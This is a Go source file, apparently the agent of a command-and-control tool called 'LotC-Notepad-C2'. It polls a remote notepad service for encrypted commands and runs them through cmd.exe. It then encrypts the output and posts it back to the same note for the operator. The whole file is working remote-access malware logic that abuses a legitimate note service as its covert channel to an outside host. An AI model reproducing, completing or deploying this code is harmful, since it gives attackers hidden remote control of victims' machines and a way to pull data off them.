package main

import (
	"fmt"
	"log"
	"os/exec"
	"strings"
	"time"

	"github.com/uokik/LotC-Notepad-C2/internal/commands"
	"github.com/uokik/LotC-Notepad-C2/internal/config"
	"github.com/uokik/LotC-Notepad-C2/internal/protocol"
	"github.com/uokik/LotC-Notepad-C2/internal/transport"
)

func main() {

	var lastCmd string
	fmt.Println("Agent started")
	for {
		rawHex, err := transport.FetchCommand(config.NoteID, config.SessionToken)
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}

		if strings.TrimSpace(rawHex) == "" {
			time.Sleep(5 * time.Second)
			continue
		}

		decryptedBytes, err := protocol.Decrypt(config.AgentPrivateKey, rawHex)
		if err != nil {
			log.Printf("Decrypt error %v\n", err)
			time.Sleep(5 * time.Second)
			continue
		}

		decoded := strings.TrimSpace(string(decryptedBytes))
		log.Printf("decrypted successfully %s\n", decoded)

		if strings.HasPrefix(decoded, "v91:") {
			cmdRun := strings.TrimPrefix(decoded, "v91:")
			if cmdRun != lastCmd {
				var output []byte
				var err error

				res, handled, internalErr := commands.ExecuteCommand(cmdRun)
				if handled {
					output = []byte(res)
					err = internalErr
				} else {
					cmd := exec.Command("cmd.exe", "/c", cmdRun)
					output, err = cmd.CombinedOutput()
				}

				// commands.ExecuteCommand(cmdRun)
				// cmd := exec.Command("cmd.exe", "/c", cmdRun)
				// output, err := cmd.CombinedOutput()

				fmt.Printf("%s\n", output)

				var resultText string

				if err != nil {
					resultText = fmt.Sprintf("err %v\n%s", err, string(output))
				} else {
					resultText = string(output)
				}

				log.Printf("Command output:\n%s\n", resultText)

				responsePayload := "v92:" + resultText
				hexContent, err := protocol.Encrypt(config.OperatorPublicKey, []byte(responsePayload))
				if err != nil {
					log.Printf("error while decrypting %v\n", err)
					time.Sleep(5 * time.Second)
					continue
				}

				log.Println("sending output..")

				_ = transport.UpdateContent(config.NoteID, config.SessionToken, config.EditID, hexContent)

				lastCmd = cmdRun
			}
		}
		time.Sleep(5 * time.Second)
	}
}
